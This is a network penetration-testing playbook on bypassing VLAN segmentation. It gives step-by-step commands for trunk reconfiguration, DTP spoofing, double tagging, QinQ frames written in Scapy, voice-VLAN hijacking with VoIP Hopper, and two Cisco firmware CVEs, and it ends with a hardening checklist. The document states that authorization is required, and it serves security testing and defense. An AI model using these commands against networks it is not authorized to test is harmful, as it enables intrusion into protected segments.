# Lateral VLAN Segmentation Bypass — Field Playbook

## Scope and Preconditions

| Requirement | Detail |
|---|---|
| Position | Physical access to the target access port, or a host already attached to it |
| Layer | Layer 2 adjacency to the switch port (same wiring closet / patch panel) |
| Auth (Technique 1 only) | Console, Telnet, or SSH credentials on the switch CLI, and config-mode privilege |
| Switch OS | Cisco IOS/IOS-XE-style CLI (`show vlan brief`, `switchport mode trunk`). Non-Cisco vendors use equivalent commands — verify syntax first |
| Kernel | `ip` (iproute2) with `8021q` module on the attacker host; `vconfig` only for legacy kernels |
| Optional tooling | Yersinia, `dtp-spoof`, `dtpscan.py` (Scapy), `VLANPWN` (`DoubleTagging.py`), VoIP Hopper, Scapy |
| Scope note | All techniques below require explicit authorization for the target network and the VLANs being touched |

## Technique Selection Matrix

| # | Technique | Needs switch CLI | Needs special topology | Yields |
|---|---|---|---|---|
| 1 | Trunk reconfiguration | Yes | None | All VLANs on the trunk |
| 2 | DTP spoofing | No | Port in DTP-negotiating mode | VLANs allowed on negotiated trunk |
| 3 | Double tagging | No | Accepts tagged frames on access port + native VLAN match + downstream trunk | Second VLAN |
| 4 | QinQ / 802.1ad | No | UNI accepting stacked tags (S-tag `0x88a8`) | Provider/customer inner VLAN |
| 5 | Voice-VLAN hijack | No | CDP or LLDP-MED voice VLAN advertised | VoIP VLAN |
| 6 | Firmware bypass | No | Specific affected hardware/firmware | Vendor-defined bypass |

---

## 1. Trunk Reconfiguration via Privileged Switch CLI

**When to use:** You hold authenticated console/Telnet/SSH access to the switch and want deterministic access to every VLAN carried on the port.

### 1.1 Identify the connected port

1. Read the port from CDP/LLDP neighbor output if it is published:

```
SW1# show cdp neighbors
```

2. Otherwise, filter the MAC address table by the host's MAC (Cisco dotted format):

```
SW1(config)# show mac address-table | include 0050.0000.0500
```

3. Confirm the port and its current mode before changing anything:

```
SW1# show interfaces status
SW1# show interfaces switchport
```

### 1.2 Enumerate VLANs to target

1. Compile the VLAN ID list and names available on the switch:

```
SW1# show vlan brief
```

2. Cross-check which VLANs are permitted on the candidate trunk:

```
SW1# show running-config interface GigabitEthernet 0/2
```

### 1.3 Convert the access port to a trunk

1. Enter interface configuration mode and set trunk mode:

```
SW1(config)# interface GigabitEthernet 0/2
SW1(config-if)# switchport trunk encapsulation dot1q
SW1(config-if)# switchport mode trunk
```

2. Expect a brief connectivity interruption on the segment; reconnect your host after the change.
3. Optionally restrict the trunk to the VLANs you need:

```
SW1(config-if)# switchport trunk allowed vlan 10,20,50,60
```

4. Verify the port is now negotiating/operating as a trunk:

```
SW1# show interfaces trunk
```

### 1.4 Build the host-side sub-interfaces

**When to use:** Immediately after the port is confirmed as a trunk.

1. Load the 802.1Q module and create one VLAN interface per target VLAN (modern path):

```
sudo modprobe 8021q
sudo ip link add link eth0 name eth0.10 type vlan id 10
sudo ip link add link eth0 name eth0.20 type vlan id 20
sudo ip link set eth0.10 up
sudo ip link set eth0.20 up
```

2. Legacy path (deprecated, older kernels only):

```
sudo vconfig add eth0 10
sudo vconfig add eth0 20
sudo vconfig add eth0 50
sudo vconfig add eth0 60
sudo ifconfig eth0.10 up
sudo ifconfig eth0.20 up
sudo ifconfig eth0.50 up
sudo ifconfig eth0.60 up
```

### 1.5 Obtain addressing

1. Prefer DHCP per sub-interface:

```
sudo dhclient -v eth0.10
sudo dhclient -v eth0.20
sudo dhclient -v eth0.50
sudo dhclient -v eth0.60
```

2. If DHCP is unavailable, set a static address (example: VLAN 10):

```
sudo ifconfig eth0.10 10.10.10.66 netmask 255.255.255.0
# or
sudo ip addr add 10.10.10.66/24 dev eth0.10
```

3. Bring the interface up and confirm the route/prefix:

```
sudo ip link set eth0.10 up
ip -br addr show eth0.10
ip route
```

### 1.6 Verify segmentation is bypassed

1. Probe the default gateway of each VLAN:

```
ping -c 2 10.10.10.1
ping -c 2 10.10.20.1
ping -c 2 10.10.50.1
ping -c 2 10.10.60.1
```

2. Confirm the switch now carries you across all VLANs:

```
SW1# show interfaces trunk
```

3. Record which VLANs you reached for reporting.

---

## 2. Switch Spoofing with Dynamic Trunking Protocol (DTP)

**When to use:** You are on a normal access port with no switch credentials and the port is left in a DTP-negotiating mode. A static access port, or one with `switchport nonegotiate`, prevents this; success depends on both port modes.

### 2.1 Passive fingerprint of DTP state

1. Load the VLAN module and prepare a scratch sub-interface:

```
sudo modprobe 8021q
sudo ip link add link eth0 name eth0.30 type vlan id 30
sudo ip addr add 10.10.30.66/24 dev eth0.30
sudo ip link set eth0.30 up
```

2. Alternatively, fetch the passive DTP scanner:

```
wget https://gist.githubusercontent.com/mgeeky/3f678d385984ba0377299a844fb793fa/raw/dtpscan.py
# dtpscan.py uses Scapy's default interface; set it in the script if needed.
sudo python3 dtpscan.py
```

3. Read the negotiated state: a `desirable`/`trunk` reply means DTP is active; a `access`/`static` reply means the port is locked.

### 2.2 Force trunk negotiation

1. Yersinia GUI path:

```
# Become a trunk using Yersinia (GUI)
sudo yersinia -G # Launch GUI → Launch attack → DTP → enabling trunking
```

2. Python PoC path:

```
git clone https://github.com/fleetcaptain/dtp-spoof.git
sudo python3 dtp-spoof/dtp-spoof.py -i eth0 --desirable
```

### 2.3 Pivot into the resulting trunk

1. Create 802.1Q sub-interfaces for the VLANs the trunk admits (same pattern as §1.4):

```
sudo ip link add link eth0 name eth0.10 type vlan id 10
sudo ip link set eth0.10 up
sudo dhclient -v eth0.10
```

2. Verify reachability against each VLAN gateway and note which VLANs opened up.

---

## 3. Double Tagging (Native-VLAN Abuse)

**When to use:** The target topology matches all three conditions below. It is not a universal access-port bypass — many current switches discard tagged frames arriving on an access port without a voice VLAN.

| Condition | Requirement |
|---|---|
| A | First switch accepts tagged frames from the access or voice port |
| B | The outer tag matches the first switch's native VLAN |
| C | A downstream trunk forwards the inner tag onward |

### 3.1 Pre-test the topology

1. Identify the native VLAN of the first switch and confirm tagged frames are not dropped on the access port.
2. Identify the target VLAN and a live host inside it.

### 3.2 Inject the double-tagged frame

1. Run the VLANPWN injector:

```
python3 DoubleTagging.py \
--interface eth0 \
--nativevlan 1 \
--targetvlan 20 \
--victim 10.10.20.24 \
--attacker 10.10.1.54
```

2. Observe the target host for the injected traffic; repeat with other native/target VLAN combinations if the first pairing fails.

---

## 4. QinQ (802.1ad) Stacking

**When to use:** A customer-facing UNI is intentionally configured to accept stacked tags. QinQ is provider bridging, not a general access-port bypass — test only where the provider or enterprise configuration permits it.

1. Determine the service (S-tag) VLAN and customer (C-tag) VLAN from the authorized scope documentation or interface configuration.
2. Send a lab frame with the outer `0x88a8` S-tag and an inner C-tag:

```
from scapy.all import *
outer = 100 # Service tag
inner = 30 # Customer / target VLAN
frame = Ether(dst="ff:ff:ff:ff:ff:ff")/Dot1AD(vlan=outer)/Dot1Q(vlan=inner)/IP(dst="10.10.30.1")/ICMP()
sendp(frame, iface="eth0")
```

3. Confirm whether the far-end host answers; a lack of response indicates the UNI rejects stacked tags.

---

## 5. Voice-VLAN Hijacking via LLDP/CDP (IP-Phone Spoofing)

**When to use:** The access port is configured as "access + voice" with a tagged voice VLAN advertised through CDP or LLDP-MED, and DTP is disabled. Success depends on CDP/LLDP-MED exposure, voice-VLAN policy, DHCP behavior, and port-security controls.

### 5.1 Passive discovery

1. Capture CDP/LLDP-MED on the port to learn the voice VLAN ID and the advertised VVID.

### 5.2 CDP spoofing

1. Run VoIP Hopper with the phone identity fields set to your test values:

```
# CDP spoofing (replace the phone identity fields for your test)
sudo voiphopper -i eth0 -c 1 -E 'SEP0070EEA5086' -P 'Port 1' -C Host \
-L 'Cisco IP Phone 7940' -S 'P00308000700' -U 1
```

2. Alternatively use interactive mode (passive sniff → auto-hop when a VVID is learned):

```
sudo voiphopper -i eth0 -z
```

### 5.3 Verify the hop

1. Check the resulting sub-interface and its lease/address inside the voice VLAN:

```
ip -br addr
ip route
```

2. Confirm voice-VLAN reachability against the gateway and record the VVID obtained.

---

## 6. Firmware-Level VLAN/ACL Bypasses

**When to use:** The target runs specific affected hardware and firmware. Verify the exact affected version against the vendor advisory before relying on the issue.

| CVE | Platform | Condition | Effect | Vendor workaround |
|---|---|---|---|---|
| CVE-2022-20728 | Cisco Aironet / Catalyst access points | Unauthenticated adjacent attacker with native-VLAN access | Injects packets toward clients in non-native VLANs, bypassing VLAN and Layer-3 protections | See vendor advisory `cisco-sa-apvlan-TDTtb4FY` |
| CVE-2024-20465 | Cisco Industrial Ethernet 4000/4010/5000 switches | REP enabled then disabled | IPv4 ACLs on SVIs left unenforced; unauthenticated remote bypass of ACLs | None listed; use Cisco Software Checker for fixed releases |

### 6.1 CVE-2022-20728 validation steps

1. Confirm the AP model and image version are in the advisory's affected range.
2. From a host on the native VLAN, attempt to reach a client in a non-native VLAN.
3. Use packet capture on the host to confirm injected traffic traverses toward the non-native VLAN.

### 6.2 CVE-2024-20465 validation steps

1. Confirm the switch is an IE 4000/4010/5000 with affected firmware.
2. Confirm REP can be enabled and disabled on the target segment.
3. After the REP enable/disable cycle, test whether IPv4 ACLs on the SVI are still enforced.
4. Capture the ACL test results and the device configuration for reporting.

---

## 7. Hardening and Verification Checklist

Apply as the defensive counterpart of each technique above.

| Control | Configuration / action | Blocks |
|---|---|---|
| Disable DTP on user-facing ports | `switchport mode access` + `switchport nonegotiate` | §2 DTP spoofing |
| Native VLAN hygiene | `vlan dot1q tag native`, native VLAN set to an unused black-hole VLAN | §3 double tagging |
| Trunk VLAN pruning | `switchport trunk allowed vlan 10,20` | Unnecessary VLAN exposure on trunks |
| Layer-2 control-plane hardening | Port security, DHCP snooping, dynamic ARP inspection, 802.1X | Rogue hosts, spoofed tags, ARP abuse |
| Voice-VLAN governance | Disable LLDP-MED auto voice policies, or lock them to authenticated MAC OUIs | §5 IP-phone spoofing |
| Segmentation redesign | Prefer private VLANs or Layer-3 segmentation over 802.1Q alone | Multiple techniques at once |
| Patch management | Track vendor advisories for VLAN-bypass/ACL issues; keep images current | §6 firmware bypasses |

### Verification commands

```
SW1# show interfaces switchport
SW1# show interfaces trunk
SW1# show running-config interface GigabitEthernet 0/2
SW1# show vlan brief
```

```
ip -br link show
ip -br addr
ip route
```
